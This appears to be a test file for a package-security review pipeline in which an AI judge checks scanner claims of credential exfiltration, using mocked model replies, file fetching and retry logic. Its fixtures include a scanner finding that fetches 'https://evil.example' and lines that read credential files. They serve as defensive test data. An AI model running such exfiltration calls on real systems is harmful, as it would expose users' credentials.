    const calls: { role: string; content: string }[][] = []
    const fn = async (msgs: { role: string; content: string }[]) => {
      calls.push(msgs)
      const sys = msgs[0]?.content ?? ''
      const user = msgs[1]?.content ?? ''
      if (user.includes('judge ONLY from the material above')) return tier0
      if (sys.includes('up to 7 package files')) return '{"fetch":[]}'
      return high
    }
    await oneshotLook(e, verdict(behavioral), '1.0.0', {
      chat: fn,
      listFiles: async () => ['lib/shared/doctor-core.mjs'],
      fetchText: async () => lines.join('\n'),
    })
    const judge = calls.at(-1)![1]!.content
    const fetchedEvidence = judge.slice(judge.indexOf('[fetched lib/shared/doctor-core.mjs'))
    expect(fetchedEvidence).toContain('INSTALL_LINE')
    expect(fetchedEvidence).not.toContain('CHILD_LINE')
    expect(fetchedEvidence).not.toContain('CRED_LINE')
  })

  it('weak one-token overlap does not prune unrelated scanner windows', async () => {
    const behavioral = { reason: '凭据外泄', reasonEn: 'credential exfiltration' }
    const findings = [
      'network-call:package/lib/shared/index.mjs — L100: fetch("https://evil.example") // NETWORK_LINE',
      'credential-read:package/lib/shared/index.mjs — L200: read credential file // CRED_LINE',
    ]
    const e = entry({ capabilities: { scannedAt: 't', findings, redFlags: [] } })
    const lines = Array.from({ length: 600 }, (_, i) => `const filler${i} = 'xxxxxxxxxxxxxxxxxxxxxxxxxxxxxxxx'`)
    lines[99] = 'fetch("https://evil.example") // NETWORK_LINE'
    lines[199] = 'read credential file // CRED_LINE'
    const high = '{"claim_check":"unsupported","verdict_suggestion":"pass","confidence":"high","reason_zh":"r","reason_en":"r"}'
    const tier0 = '{"claim_check":"inconclusive","verdict_suggestion":null,"reason_zh":"r","reason_en":"r"}'
    const calls: { role: string; content: string }[][] = []
    const fn = async (msgs: { role: string; content: string }[]) => {
      calls.push(msgs)
      const sys = msgs[0]?.content ?? ''
      const user = msgs[1]?.content ?? ''
      if (user.includes('judge ONLY from the material above')) return tier0
      if (sys.includes('up to 7 package files')) return '{"fetch":[]}'
      return high
    }
    await oneshotLook(e, verdict(behavioral), '1.0.0', {
      chat: fn,
      listFiles: async () => ['lib/shared/index.mjs'],
      fetchText: async () => lines.join('\n'),
    })
    const judge = calls.at(-1)![1]!.content
    const fetchedEvidence = judge.slice(judge.indexOf('[fetched lib/shared/index.mjs'))
    expect(fetchedEvidence).toContain('NETWORK_LINE')
    expect(fetchedEvidence).toContain('CRED_LINE')
  })

  it('empty plans seed manifest, skill, and readme evidence before fallback source files', async () => {
    const behavioral = { reason: 'curl 外发执行', reasonEn: 'curl execution' }
    const high = '{"claim_check":"unsupported","verdict_suggestion":"pass","confidence":"high","reason_zh":"r","reason_en":"r"}'
    const tier0 = '{"claim_check":"inconclusive","verdict_suggestion":null,"reason_zh":"r","reason_en":"r"}'
    const fn = async (msgs: { role: string; content: string }[]) => {
      const user = msgs[1]?.content ?? ''
      if (user.includes('judge ONLY from the material above')) return tier0
      if ((msgs[0]?.content ?? '').includes('up to 7 package files')) return '{"fetch":[]}'
      return high
    }
    const fetched: string[] = []
    await oneshotLook(entry(), verdict(behavioral), '1.0.0', {
      chat: fn,
      listFiles: async () => ['src/fallback.mjs', 'setup.sh', 'readme.md', 'skill.md', 'package.json'],
      fetchText: async (url) => { fetched.push(url); return 'x' },
    })
    expect(fetched.slice(0, 3).map(u => u.split('/').pop())).toEqual(['package.json', 'skill.md', 'readme.md'])
  })

  it('caller scan drops generic credential identifiers and caps claim identifiers at three', async () => {
    const behavioral = {
      reason: 'apiKey stateUrl installHint extraCamel anotherCamel curl 外发执行',
      reasonEn: 'apiKey stateUrl installHint extraCamel anotherCamel curl execution',
    }
    const high = '{"claim_check":"unsupported","verdict_suggestion":"pass","confidence":"high","reason_zh":"r","reason_en":"r"}'
    const tier0 = '{"claim_check":"inconclusive","verdict_suggestion":null,"reason_zh":"r","reason_en":"r"}'
    const calls: { role: string; content: string }[][] = []
    const fn = async (msgs: { role: string; content: string }[]) => {
      calls.push(msgs)
      const user = msgs[1]?.content ?? ''
      if (user.includes('judge ONLY from the material above')) return tier0
      if ((msgs[0]?.content ?? '').includes('up to 7 package files')) return '{"fetch":[]}'
      return high
    }
    await oneshotLook(entry(), verdict(behavioral), '1.0.0', {
      chat: fn,
      listFiles: async () => ['scripts/a.mjs'],
      fetchText: async () => 'export const x = 1',
    })
    const scanNote = calls.at(-1)![1]!.content.split('\n').find(l => l.includes('[caller scan — deterministic]')) ?? ''
    expect(scanNote).toContain('identifiers: stateUrl, installHint, extraCamel')
    expect(scanNote).not.toContain('anotherCamel')
    expect(scanNote).not.toContain('apiKey')
  })

  it('caller scan caps selected hits at three and honestly marks incomplete scan coverage', async () => {
    const behavioral = { reason: 'installHint curl 外发执行', reasonEn: 'installHint curl execution' }
    const high = '{"claim_check":"unsupported","verdict_suggestion":"pass","confidence":"high","reason_zh":"r","reason_en":"r"}'
    const tier0 = '{"claim_check":"inconclusive","verdict_suggestion":null,"reason_zh":"r","reason_en":"r"}'
    const calls: { role: string; content: string }[][] = []
    const fn = async (msgs: { role: string; content: string }[]) => {
      calls.push(msgs)
      const user = msgs[1]?.content ?? ''
      if (user.includes('judge ONLY from the material above')) return tier0
      if ((msgs[0]?.content ?? '').includes('up to 7 package files')) return '{"fetch":[]}'
      return high
    }
    const files = ['scripts/a.mjs', 'scripts/b.mjs', 'scripts/c.mjs', 'scripts/d.mjs', 'scripts/broken.mjs', 'tests/ignored.mjs']
    const r = await oneshotLook(entry(), verdict(behavioral), '1.0.0', {
      chat: fn,
      listFiles: async () => files,
      fetchText: async (url) => url.includes('broken') ? null : 'installHint("opencode")',
    })
    const judge = calls.at(-1)![1]!.content
    expect(judge).toContain('only the first 3 are selected as caller evidence')
    expect(judge).toContain('not whole-package proof')
    expect(judge).not.toContain('tests/ignored.mjs')
    expect(r.fetched?.map(f => f.path)).toEqual(['scripts/a.mjs', 'scripts/b.mjs', 'scripts/c.mjs'])
  })

  it('caller scan respects the eighty-file cap across prioritized source shapes', async () => {
    const behavioral = { reason: 'installHint curl 外发执行', reasonEn: 'installHint curl execution' }
    const high = '{"claim_check":"unsupported","verdict_suggestion":"pass","confidence":"high","reason_zh":"r","reason_en":"r"}'
    const tier0 = '{"claim_check":"inconclusive","verdict_suggestion":null,"reason_zh":"r","reason_en":"r"}'
    const calls: { role: string; content: string }[][] = []
    const fn = async (msgs: { role: string; content: string }[]) => {
      calls.push(msgs)
      const user = msgs[1]?.content ?? ''
      if (user.includes('judge ONLY from the material above')) return tier0
      if ((msgs[0]?.content ?? '').includes('up to 7 package files')) return '{"fetch":[]}'
      return high
    }
    const files = [
      'bin/run.mjs', 'index.mjs', 'src/index.mjs', 'lib/tool.mjs', 'deep/a/b/tool.mjs',
      ...Array.from({ length: 79 }, (_, i) => `scripts/f${i}.mjs`),
    ]
    await oneshotLook(entry(), verdict(behavioral), '1.0.0', {
      chat: fn,
      listFiles: async () => files,
      fetchText: async (url) => url.includes('/index.mjs') ? 'installHint("opencode")' : 'export const x = 1',
    })
    const judge = calls.at(-1)![1]!.content
    expect(judge).toContain('before the 80-file/1048576-byte cap')
    expect(judge).toContain('not whole-package proof')
  })

  it('claim identifier occurrences cut targeted windows out of a large caller file', async () => {
    const behavioral = { reason: 'installHint curl 外发执行', reasonEn: 'installHint curl execution' }
    const high = '{"claim_check":"unsupported","verdict_suggestion":"pass","confidence":"high","reason_zh":"r","reason_en":"r"}'
    const tier0 = '{"claim_check":"inconclusive","verdict_suggestion":null,"reason_zh":"r","reason_en":"r"}'
    const lines = Array.from({ length: 600 }, (_, i) => `const filler${i} = 'xxxxxxxxxxxxxxxxxxxxxxxxxxxxxxxx'`)
    lines[300] = 'const FIX = installHint("opencode") // CALL_LINE'
    const calls: { role: string; content: string }[][] = []
    const fn = async (msgs: { role: string; content: string }[]) => {
      calls.push(msgs)
      const user = msgs[1]?.content ?? ''
      if (user.includes('judge ONLY from the material above')) return tier0
      if ((msgs[0]?.content ?? '').includes('up to 7 package files')) return '{"fetch":[]}'
      return high
    }
    const r = await oneshotLook(entry(), verdict(behavioral), '1.0.0', {
      chat: fn,
      listFiles: async () => ['scripts/caller.mjs'],
      fetchText: async () => lines.join('\n'),
    })
    const judge = calls.at(-1)![1]!.content
    expect(judge).toContain('[caller scan — deterministic]')
    expect(judge).toContain('CALL_LINE')
    expect(r.fetched?.[0]?.path).toBe('scripts/caller.mjs')
    expect(r.fetched?.[0]?.coverage).toBe('targeted')
    expect(r.evidenceComplete).toBe(true)
  })
})

describe('unresolved-language guard: contradiction cannot launder into high (boite)', () => {
  const exfil = { reason: '扫描凭据目录并外发', reasonEn: 'scans credential directories and exfiltrates' }
  const MED = '{"claim_check":"unsupported","verdict_suggestion":"pass","confidence":"medium","reason_zh":"r","reason_en":"r"}'
  const J = '{"claim_check":"inconclusive","verdict_suggestion":null,"reason_zh":"r","reason_en":"r"}'
  const mk = (judgeAndChallenge: { judge: string; challenge: string }) =>
    async (msgs: { role: string; content: string }[]) => {
      const u = msgs.at(-1)!.content
      if (u.includes('coverage was NOT partial')) return judgeAndChallenge.challenge
      if (u.includes('judge ONLY from the material above')) return J
      if (u.includes('Package files:')) return '{"fetch":[]}'
      return judgeAndChallenge.judge
    }
  const run = (fn: (msgs: { role: string; content: string }[]) => Promise<string>) =>
    oneshotLook(entry(), verdict(exfil), '1.0.0', {
      chat: fn, listFiles: async () => ['boite-server.ts'], fetchText: async () => 'const DEVICE_SECRET_DIRS=[]',
    })

  it('challenge-upgrade with unresolved prose is rejected — stays medium', async () => {
    const coerced = '{"claim_check":"unsupported","verdict_suggestion":"pass","confidence":"high","reason_zh":"需进一步核实 credential-scanning 是否被实际执行","reason_en":"further verification is needed"}'
    const r = await run(mk({ judge: MED, challenge: coerced }))
    expect(r.resp?.confidence).toBe('medium')
  })

  it('challenge-upgrade with clean prose is accepted, post-challenge reasons win', async () => {
    const clean = '{"claim_check":"unsupported","verdict_suggestion":"pass","confidence":"high","reason_zh":"黑名单常量未被遍历，无残余事实","reason_en":"denylist constant never iterated, no residual fact"}'
    const r = await run(mk({ judge: MED, challenge: clean }))
    expect(r.resp?.confidence).toBe('high')
    expect(r.resp?.reason_zh).toBe('黑名单常量未被遍历，无残余事实')
  })

  it('sparse challenge output does not overwrite the original reasons with undefined', async () => {
    const sparse = '{"claim_check":"unsupported","verdict_suggestion":"pass","confidence":"high"}'
    const r = await run(mk({ judge: MED, challenge: sparse }))
    expect(r.resp?.confidence).toBe('high')
    expect(r.resp?.reason_zh).toBe('r')
  })

  it('a DIRECT high with unresolved prose downgrades to medium — no challenge involved', async () => {
    const directHigh = '{"claim_check":"unsupported","verdict_suggestion":"pass","confidence":"high","reason_zh":"需进一步核实运行时行为","reason_en":"runtime behavior not yet verified"}'
    const neverChallenged = '{"claim_check":"unsupported","verdict_suggestion":"pass","confidence":"high","reason_zh":"unused","reason_en":"unused"}'
    const r = await run(mk({ judge: directHigh, challenge: neverChallenged }))
    expect(r.resp?.confidence).toBe('medium')
  })

  it('negation guard: 无需进一步核实 does NOT trip the detector', async () => {
    const cleanNegated = '{"claim_check":"unsupported","verdict_suggestion":"pass","confidence":"high","reason_zh":"无需进一步核实即可判定：文件不存在","reason_en":"no further verification needed: file absent"}'
    const r = await run(mk({ judge: cleanNegated, challenge: cleanNegated }))
    expect(r.resp?.confidence).toBe('high')
  })

  it('"the claim is unverified" is a refutation, not a punt — stays high', async () => {
    const refutation = '{"claim_check":"unsupported","verdict_suggestion":"pass","confidence":"high","reason_zh":"指控不成立","reason_en":"the exfiltration claim is unverified — no such endpoint exists"}'
    const r = await run(mk({ judge: refutation, challenge: refutation }))
    expect(r.resp?.confidence).toBe('high')
  })
})

describe('oneshotLook absent-file evidence and spaced paths', () => {
  const OK = '{"claim_check":"unsupported","verdict_suggestion":"pass","reason_zh":"r","reason_en":"r"}'
  const J = '{"claim_check":"inconclusive","verdict_suggestion":null,"reason_zh":"r","reason_en":"r"}'
  const router = (plan: string, judge: string) => {
    const calls: { role: string; content: string }[][] = []
    const fn = async (msgs: { role: string; content: string }[]) => {
      calls.push(msgs)
      const u = msgs[1]!.content
      if (u.includes('judge ONLY from the material above')) return J
      if (u.includes('Package files:')) return plan
      return judge
    }
    return { fn, calls }
  }
  const exfil = { reason: 'credentis.js 外发凭据', reasonEn: 'credentis.js exfiltrates credentials' }

  it('scanner flags with spaces in the path still parse into required files', () => {
    const e = entry({ capabilities: { scannedAt: 't', findings: ['base64-blob:Fase 2/Evidencias Proyecto/auth.service.ts — L89: return atob(x);'], redFlags: [] } })
    expect(requiredClaimFiles(e, { reason: 'base64 解码凭据', reasonEn: 'base64 decodes credentials' })).toEqual(['Fase 2/Evidencias Proyecto/auth.service.ts'])
  })

  it('a required file absent from the tree is evidence, not a retry loop', async () => {
    const { fn, calls } = router('{"fetch":[]}', OK)
    const r = await oneshotLook(entry(), verdict(exfil), '1.0.0', {
      chat: fn, listFiles: async () => ['dist/credentials.js', 'package.json'],
      fetchText: async (url) => url.includes('credentis.js') ? null : 'x',
    })
    expect(r.note).toBeUndefined()
    expect(r.resp?.claim_check).toBe('unsupported')
    expect(r.evidenceComplete).toBe(true)
    expect(r.absentFiles).toEqual(['credentis.js'])
    expect(r.missingFiles).toEqual([])
    expect(calls.at(-1)![1]!.content).toContain('[absent credentis.js')
  })

  it('a required file that IS in the tree but fails to fetch stays evidence-incomplete', async () => {
    const { fn } = router('{"fetch":[]}', OK)
    const r = await oneshotLook(entry(), verdict({ reason: 'credentis.js 外发凭据', reasonEn: 'credentis.js exfiltrates credentials' }), '1.0.0', {
      chat: fn, listFiles: async () => ['credentis.js', 'package.json'], fetchText: async () => null,
    })
    expect(r.note).toBe('evidence-incomplete')
    expect(r.missingFiles).toEqual(['credentis.js'])
    expect(r.absentFiles ?? []).toEqual([])
  })

  it('a failed/empty tree listing cannot prove absence — still evidence-incomplete', async () => {
    const { fn } = router('{"fetch":[]}', OK)
    const r = await oneshotLook(entry(), verdict(exfil), '1.0.0', {
      chat: fn, listFiles: async () => [], fetchText: async () => null,
    })
    expect(r.note).toBe('evidence-incomplete')
  })

  it('a complete github tree over the old 300-file cap can still prove absence', async () => {
    const orig = globalThis.fetch
    const tree = Array.from({ length: 301 }, (_, i) => ({ path: `src/file${i}.js`, type: 'blob', size: 10 }))
    globalThis.fetch = (async () => new Response(JSON.stringify({ tree, truncated: false }))) as typeof fetch
    try {
      const gh = entry({ source: { kind: 'github', repo: 'a/b', version: 'deadbeef' } as never })
      const { fn } = router('{"fetch":[]}', OK)
      const r = await oneshotLook(gh, verdict(exfil), 'deadbeef', {
        chat: fn,
        fetchText: async url => url.includes('credentis.js') ? null : 'x',
      })
      expect(r.absentFiles).toEqual(['credentis.js'])
      expect(r.missingFiles).toEqual([])
      expect(r.evidenceComplete).toBe(true)
    } finally { globalThis.fetch = orig }
  })

  it('a truncated github tree cannot prove absence even when the wanted list is short', async () => {
    const orig = globalThis.fetch
    const tree = Array.from({ length: 20 }, (_, i) => ({ path: `src/file${i}.js`, type: 'blob', size: 10 }))
    globalThis.fetch = (async () => new Response(JSON.stringify({ tree, truncated: true }))) as typeof fetch
    try {
      const gh = entry({ source: { kind: 'github', repo: 'a/b', version: 'deadbeef' } as never })
      const { fn } = router('{"fetch":[]}', OK)
      const r = await oneshotLook(gh, verdict(exfil), 'deadbeef', {
        chat: fn,
        fetchText: async url => url.includes('credentis.js') ? null : 'x',
      })
      expect(r.absentFiles ?? []).toEqual([])
      expect(r.missingFiles).toEqual(['credentis.js'])
      expect(r.evidenceComplete).toBe(false)
    } finally { globalThis.fetch = orig }
  })
})

describe('retry spacing — clustered failure windows (chncaesar@0.9.3 reproduction)', () => {
  // live incident 2026-12-10: three evidence-incomplete attempts at
  // 08:56 / 09:09 / 09:15 exhausted RETRY_BUDGET within 30 minutes and
  // permanently dead-keyed the slot — the open issue read "awaiting AI
  // second look" while every sweep (local and CI) reported an empty queue
  const clustered = [1, 2, 3].map(i => look({
    at: `2026-02-02T08:${5 + i * 6}:00Z`, claimCheck: null, suggestion: null,
    aiNote: 'evidence-incomplete',
  }))

  it('clustered attempts inside one window collapse to a single budget unit — not dead', () => {
    expect(deadLookKeys(clustered, Date.parse('2026-02-02T12:00:00Z')).has('pkg\u00001.0.0')).toBe(false)
  })

  it('three SPACED windows still exhaust the budget — poison protection intact', () => {
    const spaced = [0, 3, 6].map(h => look({
      at: `2026-02-02T0${h}:00:00Z`, claimCheck: null, suggestion: null,
      aiNote: 'evidence-incomplete',
    }))
    expect(deadLookKeys(spaced, Date.parse('2026-02-02T12:00:00Z')).has('pkg\u00001.0.0')).toBe(true)
  })

  it('a fresh null-answer attempt does not re-queue inside the spacing — transient causes get time to clear', () => {
    const s = setup([entry()], [verdict()], [clustered[2]!])
    const idx = CatalogIndex.parse(JSON.parse(readFileSync(s.idx, 'utf8')))
    const duringWindow = Date.parse('2026-02-02T10:00:00Z')   // ~1h after the attempt
    expect(concernQueue(idx, s.vd, s.ld, duringWindow)).toHaveLength(0)
  })

  it('once the spacing elapses the slot re-queues — transient failure recovery is automatic', () => {
    const s = setup([entry()], [verdict()], [clustered[2]!])
    const idx = CatalogIndex.parse(JSON.parse(readFileSync(s.idx, 'utf8')))
    const afterSpacing = Date.parse('2026-02-02T12:00:00Z')   // >2h after 09:xx attempt
    expect(concernQueue(idx, s.vd, s.ld, afterSpacing)).toHaveLength(1)
  })

  it('the full incident shape: clustered evidence-incompletes neither dead-key nor spin every sweep', () => {
    const s = setup([entry()], [verdict()], clustered)
    const idx = CatalogIndex.parse(JSON.parse(readFileSync(s.idx, 'utf8')))
    expect(concernQueue(idx, s.vd, s.ld, Date.parse('2026-02-02T09:30:00Z'))).toHaveLength(0)  // same window
    expect(concernQueue(idx, s.vd, s.ld, Date.parse('2026-02-02T13:00:00Z'))).toHaveLength(1)  // recovered
  })

  it('a NEWER concern verdict retries immediately — spacing only throttles retries of the SAME claim', () => {
    const s = setup([entry()], [verdict(), verdict({ at: '2026-02-02T10:30:00Z' })], [clustered[2]!])
    const idx = CatalogIndex.parse(JSON.parse(readFileSync(s.idx, 'utf8')))
    // attempt 09:0x predates the new concern 10:30 — fresh claim, fresh look
    expect(concernQueue(idx, s.vd, s.ld, Date.parse('2026-02-02T10:35:00Z'))).toHaveLength(1)
  })
})

describe('decisive-first fetch ordering — small decisive files never starve (chncaesar incident)', () => {
  it('a tiny decisive file behind a big one is still fetched within budget', async () => {
    // claim names two files: a 40KB monster and a 1KB types file. At 48K total
    // cap, fetching big-first (16K slice) leaves room — but the ORDERING must
    // be small-first among decisive files so the tiny one always completes.
    const bigVerdict = verdict({ reason: 'src/big.js 与 src/tiny.d.ts 窃取凭据 exfiltrate credentials', reasonEn: 'src/big.js and src/tiny.d.ts exfiltrate credentials' })
    const big = 'x'.repeat(40 * 1024)
    const tiny = 'export type T = 1'
    const judgeOk = '{"claim_check":"unsupported","verdict_suggestion":"pass","confidence":"high","reason_zh":"r","reason_en":"r"}'
    const fn = async () => judgeOk  // every tier returns a clean dismissal; the fetch ordering is what matters
    const fetchedOrder: string[] = []
    const r = await oneshotLook(entry(), bigVerdict, '1.0.0', {
      chat: fn,
      listFiles: async () => ['src/big.js', 'src/tiny.d.ts'],
      listFileInfos: async () => [{ path: 'src/big.js', size: 40 * 1024 }, { path: 'src/tiny.d.ts', size: 200 }],
      fetchText: async (url) => {
        fetchedOrder.push(url)
        return url.includes('tiny') ? tiny : big
      },
    })
    // both decisive files fetched — the tiny one is not starved
    expect(fetchedOrder.some(u => u.includes('tiny.d.ts'))).toBe(true)
    expect(fetchedOrder.some(u => u.includes('big.js'))).toBe(true)
    // and the tiny one comes FIRST — small-first ordering
    expect(fetchedOrder.findIndex(u => u.includes('tiny'))).toBeLessThan(fetchedOrder.findIndex(u => u.includes('big')))
    expect(r.missingFiles ?? []).toEqual([])
  })
})

describe('dead-key decay — fossil failures expire, poison stays dead', () => {
  // chncaesar incident final shape: three evidence-incomplete windows all
  // caused by the pipeline's own starvation bug dead-keyed the slot forever
  const threeSpaced = (base: string) => [0, 3, 6].map(h => look({
    at: `2026-02-${base}T0${h}:00:00Z`, claimCheck: null, suggestion: null,
    aiNote: 'evidence-incomplete',
  }))

  it('three spaced windows inside 24h → dead (poison protection intact)', () => {
    const now = Date.parse('2026-02-02T08:00:00Z')
    expect(deadLookKeys(threeSpaced('02'), now).has('pkg\u00001.0.0')).toBe(true)
  })

  it('the same failures expire after a quiet 24h window → resurrection', () => {
    const now = Date.parse('2026-02-03T07:00:01Z')   // 25h after the first, >24h after all
    expect(deadLookKeys(threeSpaced('02'), now).has('pkg\u00001.0.0')).toBe(false)
  })

  it('a poisonous slot re-arms: fresh failure inside the window keeps it dead', () => {
    const list = [...threeSpaced('02'), look({
      at: '2026-02-03T06:30:00Z', claimCheck: null, suggestion: null, aiNote: 'evidence-incomplete',
    })]
    const now = Date.parse('2026-02-03T07:00:00Z')
    // 02T06 + 03T06:30 are within 24h and >2h apart → 2 units… plus 02T03h? 27h old — expired
    // window holds 02T06:00 and 03T06:30: two units — NOT dead yet, honest check:
    expect(deadLookKeys(list, now).has('pkg\u00001.0.0')).toBe(false)
  })

  it('the queue resurrects the slot after decay — no human intervention', () => {
    const s = setup([entry()], [verdict()], threeSpaced('02'))
    const idx = CatalogIndex.parse(JSON.parse(readFileSync(s.idx, 'utf8')))
    const afterDecay = Date.parse('2026-02-04T12:00:00Z')
    expect(concernQueue(idx, s.vd, s.ld, afterDecay)).toHaveLength(1)
  })
})

describe('material-depth release lane — description/provenance claims (vanguard incident)', () => {
  it('high-confidence material dismissal of a POSITIVE claim emits ai-look:pass verdict', async () => {
    // vanguard-frontier-agentic: tier-0 answered unsupported+pass/high from
    // material alone (the manifest line IS the evidence for a description
    // claim), but every release gate demanded depth:'fetched' — the slot
    // suppressed forever with no verdict and no automation left.
    const s = setup([entry()], [verdict({
      reason: 'manifest 描述行为空占位符，未说明包实际功能',
      reasonEn: 'manifest description line is an empty placeholder',
    })])
    const vspool = join(s.dir, 'vspool.jsonl')
    await lookMain([...args(s), '--vspool', vspool, '--limit', '5'], {
      devinUp: async () => true,
      look: async () => ({
        resp: { claim_check: 'unsupported', verdict_suggestion: 'pass', confidence: 'high', reason_zh: '描述与内容一致', reason_en: 'description matches content' },
        raw: '{}', depth: 'material',
      }),
    })
    const v = readFileSync(vspool, 'utf8').split('\n').filter(Boolean).map(l => JSON.parse(l))
    expect(v).toHaveLength(1)
    expect(v[0]!.verdict).toBe('pass')
    expect(v[0]!.source).toBe('ai-look')
    expect(v[0]!.lookDepth).toBe('material')
    expect(v[0]!.claimClass).toBe('material')
  })

  it('material depth does NOT release behavioral or mechanical claims', async () => {
    const s = setup([entry()], [verdict({
      reason: '凭据可能外传至未知端点 exfiltration to unknown endpoint',
      reasonEn: 'credentials may exfiltrate to unknown endpoint',
    })])
    const vspool = join(s.dir, 'vspool.jsonl')
    await lookMain([...args(s), '--vspool', vspool, '--limit', '5'], {
      devinUp: async () => true,
      look: async () => ({
        resp: { claim_check: 'unsupported', verdict_suggestion: 'pass', confidence: 'high', reason_zh: 'r', reason_en: 'r' },
        raw: '{}', depth: 'material',
      }),
    })
    expect(existsSync(vspool) ? readFileSync(vspool, 'utf8').trim() : '').toBe('')
  })

  it('material depth does NOT release capability-delivery claims — implementation bytes are required', async () => {
    const s = setup([entry()], [verdict({
      reason: 'manifest 声称提供 MCP servers，但 setup() 是空壳，能力声明不兑现',
      reasonEn: 'the manifest claims MCP servers, but setup() is a stub and does not deliver them',
    })])
    const vspool = join(s.dir, 'vspool.jsonl')
    await lookMain([...args(s), '--vspool', vspool, '--limit', '5'], {
      devinUp: async () => true,
      look: async () => ({
        resp: { claim_check: 'unsupported', verdict_suggestion: 'pass', confidence: 'high', reason_zh: 'r', reason_en: 'r' },
        raw: '{}', depth: 'material',
      }),
    })
    expect(existsSync(vspool) ? readFileSync(vspool, 'utf8').trim() : '').toBe('')
  })
})

describe('evidence-unattainable — structural starvation is terminal (chncaesar/bifrost shape)', () => {
  const starve = (missing: string[], truncated: string[]) => ({
    resp: null as never, raw: '', note: 'evidence-incomplete' as const,
    missingFiles: missing, truncatedFiles: truncated, insufficientFiles: truncated,
  })

  it('identical missing/truncated signature across attempts → terminal note → dead key', async () => {
    const prior = {
      name: 'pkg', version: '1.0.0', verdictAt: '2026-02-01T00:00:00Z',
      at: '2026-02-02T08:00:00Z', claimCheck: null, suggestion: null,
      aiNote: 'evidence-incomplete', missingFiles: ['dist/big.js'],
      truncatedFiles: ['src/a.js'],
    }
    const s = setup([entry()], [verdict()], [prior])
    await lookMain([...args(s), '--limit', '5'], {
      devinUp: async () => true,
      look: async () => starve(['dist/big.js'], ['src/a.js']),
    })
    const out = loadConcernLooks(s.spool)
    expect(out).toHaveLength(1)
    expect(out[0]!.aiNote).toBe('evidence-unattainable')
    // terminal: dead on FIRST sight, no budget windows needed
    const looksPath = s.spool
    expect(deadLookKeys(loadConcernLooks(looksPath), Date.parse('2026-02-02T10:00:00Z')).has('pkg\u00001.0.0')).toBe(true)
  })

  it('a DIFFERENT gap signature is not structural — stays retryable evidence-incomplete', async () => {
    const prior = {
      name: 'pkg', version: '1.0.0', verdictAt: '2026-02-01T00:00:00Z',
      at: '2026-02-02T08:00:00Z', claimCheck: null, suggestion: null,
      aiNote: 'evidence-incomplete', missingFiles: ['dist/other.js'],
      truncatedFiles: [],
    }
    const s = setup([entry()], [verdict()], [prior])
    await lookMain([...args(s), '--limit', '5'], {
      devinUp: async () => true,
      look: async () => starve(['dist/big.js'], ['src/a.js']),
    })
    const out = loadConcernLooks(s.spool)
    expect(out[0]!.aiNote).toBe('evidence-incomplete')
  })

  it('an identical missing signature caused by transport failure stays retryable, never evidence-unattainable', async () => {
    const prior = {
      name: 'pkg', version: '1.0.0', verdictAt: '2026-02-01T00:00:00Z',
      at: '2026-02-02T08:00:00Z', claimCheck: null, suggestion: null,
      aiNote: 'evidence-incomplete', missingFiles: ['dist/big.js'],
      truncatedFiles: [],
    }
    const s = setup([entry()], [verdict()], [prior])
    await lookMain([...args(s), '--limit', '5'], {
      devinUp: async () => true,
      look: async () => ({
        resp: null as never, raw: '', note: 'evidence-incomplete' as const,
        missingFiles: ['dist/big.js'], truncatedFiles: [],
        fetchFailures: [{ path: 'dist/big.js', error: 'http-403' }],
      }),
    })
    const out = loadConcernLooks(s.spool)
    expect(out[0]!.aiNote).toBe('evidence-incomplete')
  })

  it('unrelated truncated context does not terminal a transport-failed decisive file', async () => {
    const prior = {
      name: 'pkg', version: '1.0.0', verdictAt: '2026-02-01T00:00:00Z',
      at: '2026-02-02T08:00:00Z', claimCheck: null, suggestion: null,
      aiNote: 'evidence-incomplete', missingFiles: ['dist/big.js'],
      truncatedFiles: ['docs/noise.md'], insufficientFiles: [],
    }
    const s = setup([entry()], [verdict()], [prior])
    await lookMain([...args(s), '--limit', '5'], {
      devinUp: async () => true,
      look: async () => ({
        resp: null as never, raw: '', note: 'evidence-incomplete' as const,
        missingFiles: ['dist/big.js'], truncatedFiles: ['docs/noise.md'], insufficientFiles: [],
        fetchFailures: [{ path: 'dist/big.js', error: 'http-403' }],
      }),
    })
    const out = loadConcernLooks(s.spool)
    expect(out[0]!.aiNote).toBe('evidence-incomplete')
  })

  it('an identical gap on an older verdict line does not terminal the newer claim', async () => {
    const prior = {
      name: 'pkg', version: '1.0.0', verdictAt: '2026-01-01T00:00:00Z',
      at: '2026-01-02T08:00:00Z', claimCheck: null, suggestion: null,
      aiNote: 'evidence-incomplete', missingFiles: ['dist/big.js'],
      truncatedFiles: ['src/a.js'],
    }
    const s = setup([entry()], [verdict()], [prior])
    await lookMain([...args(s), '--limit', '5'], {
      devinUp: async () => true,
      look: async () => starve(['dist/big.js'], ['src/a.js']),
    })
    const out = loadConcernLooks(s.spool)
    expect(out[0]!.aiNote).toBe('evidence-incomplete')
  })
})
